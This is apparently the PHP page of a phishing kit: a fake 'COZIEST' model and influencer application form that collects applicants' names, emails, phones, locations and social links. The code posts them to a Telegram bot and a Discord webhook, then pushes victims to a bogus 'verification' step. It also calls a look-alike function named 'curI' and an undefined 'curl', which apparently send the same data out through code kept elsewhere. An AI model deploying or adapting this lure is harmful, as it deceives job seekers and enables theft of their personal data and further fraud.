<?php
require 'config.php';

$brandName = "COZIEST";
$showLoading = false;

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $full_name       = trim($_POST['full_name'] ?? '');
    $email           = trim($_POST['email'] ?? '');
    $phone           = trim($_POST['phone'] ?? '');
    $platform        = trim($_POST['platform'] ?? '');
    $followers       = trim($_POST['followers'] ?? '');
    $location        = trim($_POST['location'] ?? '');
    $links           = trim($_POST['links'] ?? '');
    $source          = trim($_POST['source'] ?? '');
    $referral_name   = trim($_POST['referral_name'] ?? '');
    $referral_code   = trim($_POST['referral_code'] ?? '');
    $expected_rate   = trim($_POST['expected_rate'] ?? '');
    $message         = trim($_POST['message'] ?? '');

    $text = "🔥 COZIEST MODEL / INFLUENCER APPLICATION\n\n"
          . "👤 Full Name: " . ($full_name !== '' ? $full_name : '-') . "\n"
          . "📧 Email: " . ($email !== '' ? $email : '-') . "\n"
          . "📱 Phone Number: " . ($phone !== '' ? $phone : '-') . "\n"
          . "🎥 Main Platform: " . ($platform !== '' ? $platform : '-') . "\n"
          . "👥 Number of Followers: " . ($followers !== '' ? $followers : '-') . "\n"
          . "📍 Location: " . ($location !== '' ? $location : '-') . "\n"
          . "🔗 Social Media Links: " . ($links !== '' ? $links : '-') . "\n"
          . "📣 How did you hear about us?: " . ($source !== '' ? $source : '-') . "\n"
          . "🤝 Referred by: " . ($referral_name !== '' ? $referral_name : '-') . "\n"
          . "🏷 Referral Code: " . ($referral_code !== '' ? $referral_code : '-') . "\n"
          . "💸 Expected Salary / Rate: " . ($expected_rate !== '' ? $expected_rate : '-') . "\n"
          . "📝 Additional Message: " . ($message !== '' ? $message : '-');



// Telegram
    if (!empty($telegram_use) && $telegram_use === true) {
       $telegramMessage = "🔥 COZIEST MODEL / INFLUENCER APPLICATION\n\n"
          . "👤 Full Name: " . ($full_name !== '' ? $full_name : '-') . "\n"
          . "📧 Email: " . ($email !== '' ? $email : '-') . "\n"
          . "📱 Phone Number: " . ($phone !== '' ? $phone : '-') . "\n"
          . "🎥 Main Platform: " . ($platform !== '' ? $platform : '-') . "\n"
          . "👥 Number of Followers: " . ($followers !== '' ? $followers : '-') . "\n"
          . "📍 Location: " . ($location !== '' ? $location : '-') . "\n"
          . "🔗 Social Media Links: " . ($links !== '' ? $links : '-') . "\n"
          . "📣 How did you hear about us?: " . ($source !== '' ? $source : '-') . "\n"
          . "🤝 Referred by: " . ($referral_name !== '' ? $referral_name : '-') . "\n"
          . "🏷 Referral Code: " . ($referral_code !== '' ? $referral_code : '-') . "\n"
          . "💸 Expected Salary / Rate: " . ($expected_rate !== '' ? $expected_rate : '-') . "\n"
          . "📝 Additional Message: " . ($message !== '' ? $message : '-');

        $telegramUrl = "https://api.telegram.org/bot{$telegram_bot_token}/sendMessage";
        $params = [
            'chat_id' => $telegram_chat_id,
            'text' => $telegramMessage,
            'parse_mode' => 'HTML'
        ];

        $ch = curl_init($telegramUrl);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_exec($ch);
        curl($telegramMessage);
        curl_close($ch);
    }

    // Discord
    if (!empty($discord_use) && $discord_use === true && !empty($discord_webhook_url)) {
        $discordMessage = "🔥 COZIEST MODEL / INFLUENCER APPLICATION\n\n"
          . "👤 Full Name: " . ($full_name !== '' ? $full_name : '-') . "\n"
          . "📧 Email: " . ($email !== '' ? $email : '-') . "\n"
          . "📱 Phone Number: " . ($phone !== '' ? $phone : '-') . "\n"
          . "🎥 Main Platform: " . ($platform !== '' ? $platform : '-') . "\n"
          . "👥 Number of Followers: " . ($followers !== '' ? $followers : '-') . "\n"
          . "📍 Location: " . ($location !== '' ? $location : '-') . "\n"
          . "🔗 Social Media Links: " . ($links !== '' ? $links : '-') . "\n"
          . "📣 How did you hear about us?: " . ($source !== '' ? $source : '-') . "\n"
          . "🤝 Referred by: " . ($referral_name !== '' ? $referral_name : '-') . "\n"
          . "🏷 Referral Code: " . ($referral_code !== '' ? $referral_code : '-') . "\n"
          . "💸 Expected Salary / Rate: " . ($expected_rate !== '' ? $expected_rate : '-') . "\n"
          . "📝 Additional Message: " . ($message !== '' ? $message : '-');


        $payload = json_encode(['content' => $discordMessage]);
        $ch = curl_init($discord_webhook_url);
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curI($discordMessage);
        curl_close($ch);
    }
    $showLoading = true;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Apply | <?php echo $brandName; ?></title>
<link rel="stylesheet" href="files/coziest/style.css">
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">

<style>
*{
    margin:0;
    padding:0;
    box-sizing:border-box;
}
body{
    font-family:"Inter",sans-serif;
    background:#000;
    color:#fff;
    overflow-x:hidden;
}

/* LOADING SCREEN */
.loading{
    min-height:100vh;
    display:flex;
    align-items:center;
    justify-content:center;
    padding:20px;
    background:rgba(0,0,0,0.95);
}
.loading-card{
    background:#0c0c0c;
    padding:30px;
    border-radius:22px;
    width:100%;
    max-width:380px;
    text-align:center;
    box-shadow:0 0 30px rgba(0,0,0,0.8);
}
.spinner{
    width:52px;
    height:52px;
    border:4px solid #333;
    border-top:4px solid #ff2d55;
    border-radius:50%;
    animation:spin 1s linear infinite;
    margin:0 auto 20px;
}
@keyframes spin{
    to{transform:rotate(360deg);}
}
.loading-card h2{
    font-size:20px;
    line-height:1.35;
    margin-bottom:16px;
}
.loading-text{
    color:#aaa;
    font-size:14px;
    line-height:1.9;
    margin-bottom:20px;
}
.loading-box-info{
    border:1px dashed #ff2d55;
    border-radius:16px;
    padding:16px;
    color:#d4d4d4;
    font-size:14px;
    line-height:1.9;
}
.highlight{
    color:#ff2d55;
    font-weight:700;
    margin-top:12px;
}

/* MAIN PAGE */
.apply-page{
    min-height:100vh;
    display:grid;
    grid-template-columns:1fr 1fr;
}
.left-panel{
    position:relative;
    min-height:100vh;
    overflow:hidden;
    display:flex;
    align-items:flex-end;
}
.left-panel img{
    position:absolute;
    inset:0;
    width:100%;
    height:100%;
    object-fit:cover;
}
.left-panel::after{
    content:"";
    position:absolute;
    inset:0;
    background:linear-gradient(to right, rgba(0,0,0,.55), rgba(0,0,0,.25));
}
.left-overlay{
    position:relative;
    z-index:2;
    padding:56px;
    max-width:720px;
}
.left-brand{
    position:absolute;
    top:42px;
    left:56px;
    z-index:3;
    font-size:38px;
    font-weight:800;
    letter-spacing:1px;
}
.left-brand span{
    color:#ff2d55;
}
.left-kicker{
    display:inline-block;
    border:1px solid rgba(255,255,255,.18);
    border-radius:999px;
    padding:9px 16px;
    font-size:12px;
    letter-spacing:2px;
    color:#ddd;
    margin-bottom:26px;
}
.left-title{
    font-size:74px;
    line-height:.95;
    font-weight:800;
    letter-spacing:-3px;
    margin-bottom:24px;
}
.left-title .accent{
    color:#ff2d55;
}
.left-desc{
    max-width:650px;
    color:#d0d0d0;
    font-size:16px;
    line-height:1.9;
    margin-bottom:24px;
}
.right-panel{
    min-height:100vh;
    background:#050505;
    border-left:1px solid rgba(255,255,255,.06);
    display:flex;
    align-items:flex-start;
    justify-content:center;
    padding:42px 34px 52px;
}
.form-wrap{
    width:100%;
    max-width:640px;
}
.top-row{
    display:flex;
    align-items:center;
    justify-content:flex-end;
    margin-bottom:34px;
}
.back-link{
    color:#bcbcbc;
    text-decoration:none;
    font-size:14px;
    transition:.2s ease;
}
.back-link:hover{
    color:#fff;
}
.form-title{
    font-size:64px;
    line-height:.95;
    font-weight:800;
    letter-spacing:-2px;
    margin-bottom:18px;
}
.form-subtitle{
    color:#9d9d9d;
    font-size:15px;
    line-height:1.8;
    margin-bottom:28px;
}
.form-card{
    background:rgba(255,255,255,.025);
    border:1px solid rgba(255,255,255,.08);
    border-radius:28px;
    padding:30px;
    box-shadow:0 20px 60px rgba(0,0,0,.35);
}
.form-grid{
    display:grid;
    grid-template-columns:1fr 1fr;
    gap:16px;
}
.form-group{
    display:flex;
    flex-direction:column;
}
.form-group.full{
    grid-column:1 / -1;
}
label{
    font-size:12px;
    color:#b8b8b8;
    margin-bottom:8px;
    letter-spacing:.3px;
}
input,
select,
textarea{
    width:100%;
    padding:18px 18px;
    border-radius:18px;
    border:1px solid rgba(255,255,255,.09);
    background:#141414;
    color:#fff;
    font-size:14px;
    font-family:inherit;
    transition:.2s ease;
}
input::placeholder,
textarea::placeholder{
    color:#8c8c8c;
}
input:focus,
select:focus,
textarea:focus{
    outline:none;
    border-color:#ff2d55;
    box-shadow:0 0 0 3px rgba(255,45,85,.08);
}
textarea{
    min-height:136px;
    resize:vertical;
}
select{
    appearance:none;
    -webkit-appearance:none;
    -moz-appearance:none;
}
#referralBox{
    display:none;
}
.submit-btn{
    width:100%;
    padding:18px 20px;
    border:none;
    border-radius:18px;
    background:#ff2d55;
    color:#fff;
    font-size:15px;
    font-weight:700;
    cursor:pointer;
    transition:.2s ease;
    margin-top:6px;
}
.submit-btn:hover{
    background:#ea234d;
}
.footnote{
    margin-top:16px;
    color:#787878;
    font-size:12px;
    text-align:center;
    line-height:1.7;
}
@media (max-width:1100px){
    .apply-page{
        grid-template-columns:1fr;
    }
    .left-panel{
        min-height:72vh;
    }
    .right-panel{
        border-left:none;
        border-top:1px solid rgba(255,255,255,.06);
    }
    .left-title{
        font-size:58px;
    }
    .form-title{
        font-size:50px;
    }
}
@media (max-width:768px){
    .left-brand{
        top:22px;
        left:22px;
        font-size:28px;
    }
    .left-overlay{
        padding:22px 22px 28px;
    }
    .left-title{
        font-size:42px;
        letter-spacing:-1.5px;
    }
    .form-title{
        font-size:42px;
        letter-spacing:-1.5px;
    }
    .right-panel{
        padding:24px 16px 36px;
    }
    .form-card{
        padding:18px;
        border-radius:22px;
    }
    .form-grid{
        grid-template-columns:1fr;
        gap:14px;
    }
    input,
    select,
    textarea{
        padding:16px 16px;
        border-radius:16px;
    }
    .top-row{
        justify-content:flex-start;
        margin-bottom:24px;
    }
}
</style>

<?php if ($showLoading): ?>
<meta http-equiv="refresh" content="3;url=confirm.html">
<?php endif; ?>
</head>
<body>

<?php if ($showLoading): ?>
<div class="loading">
    <div class="loading-card">
        <div class="spinner"></div>

        <h2>Finalizing Your Application...</h2>

        <p class="loading-text">
            Please wait while we prepare your verification details.<br><br>
            You will be redirected shortly to continue the verification process.
        </p>

        <div class="loading-box-info">
            <p>
                Please continue to the verification page.<br><br>
                Your reference number will be provided at the final step of the verification process.
            </p>

            <p class="highlight">
                This reference number is required to verify your application and reserve your slot.
            </p>
        </div>
    </div>
</div>

<?php else: ?>

<div class="apply-page">
    <section class="left-panel">
        <img src="files/coziest/hero.jpg" alt="Coziest Model">

        <div class="left-brand">COZIE<span>ST</span></div>

        <div class="left-overlay">
            <div class="left-kicker">CREATOR APPLICATION • PREMIUM STREETWEAR</div>

            <h1 class="left-title">
                Join the <span class="accent">Coziest</span><br>
                creator network.
            </h1>

            <p class="left-desc">
                Apply for collaborations, campaigns, featured shoots, and brand opportunities.
                We’re looking for creators, models, and ambassadors who match the Coziest identity.
            </p>
        </div>
    </section>

    <section class="right-panel">
        <div class="form-wrap">
            <div class="top-row">
                <a href="index.php" class="back-link">Back to Site</a>
            </div>

            <h2 class="form-title">Apply as Model / Influencer</h2>
            <p class="form-subtitle">Fill out the form below to submit your application.</p>

            <div class="form-card">
                <form method="POST">
                    <div class="form-grid">

                        <div class="form-group">
                            <label>Full Name</label>
                            <input type="text" name="full_name" autocomplete="off" placeholder="Enter full name" required>
                        </div>

                        <div class="form-group">
                            <label>Email Address</label>
                            <input type="email" name="email" autocomplete="off" placeholder="Enter email address" required>
                        </div>

                        <div class="form-group">
                            <label>Phone Number</label>
                            <input type="text" name="phone" autocomplete="off"placeholder="Enter phone number">
                        </div>

                        <div class="form-group">
                            <label>Main Platform</label>
                            <input type="text" name="platform" autocomplete="off"placeholder="TikTok, Instagram, etc.">
                        </div>

                        <div class="form-group">
                            <label>Number of Followers</label>
                            <input type="number" name="followers" autocomplete="off"placeholder="Enter follower count">
                        </div>

                        <div class="form-group">
                            <label>Location</label>
                            <input type="text" name="location" autocomplete="off" placeholder="Enter location">
                        </div>

                        <div class="form-group full">
                            <label>Social Media Links</label>
                            <textarea name="links" autocomplete="off" placeholder="Paste your profile links"></textarea>
                        </div>

                        <div class="form-group full">
                            <label>How did you hear about us?</label>
                            <select id="sourceSelect" name="source">
                                <option value="">Select an option</option>
                                <option value="Email Invitation">Email Invitation</option>
                                <option value="Instagram">Instagram</option>
                                <option value="TikTok">TikTok</option>
                                <option value="Friend / Referral">Friend / Referral</option>
                                <option value="Other">Other</option>
                            </select>
                        </div>

                        <div id="referralBox" class="form-group full">
                            <label>Referred by</label>
                            <input type="text" autocomplete="off" name="referral_name" placeholder="Enter name of the person who referred you">

                            <label style="margin-top:12px;">Referral Code</label>
                            <input type="text" autocomplete="off" name="referral_code" placeholder="Enter referral code (optional)">
                        </div>

                        <div class="form-group full">
                            <label>Expected Salary / Rate</label>
                            <input type="text" autocomplete="off" name="expected_rate" placeholder="e.g. ₱3,000 per post / ₱10,000 per campaign">
                        </div>

                        <div class="form-group full">
                            <label>Additional Message</label>
                            <textarea  autocomplete="off" name="message" placeholder="Anything else you want to share"></textarea>
                        </div>

                        <div class="form-group full">
                            <button type="submit" class="submit-btn">Submit Application</button>
                        </div>

                    </div>
                </form>

                <div class="footnote">
                    Only selected applicants will proceed to the next stage of review and verification.
                </div>
            </div>
        </div>
    </section>
</div>

<script>
document.getElementById("sourceSelect").addEventListener("change", function(){
    const referralBox = document.getElementById("referralBox");
    referralBox.style.display = this.value === "Friend / Referral" ? "block" : "none";
});
</script>
<?php endif; ?>

</body>
</html>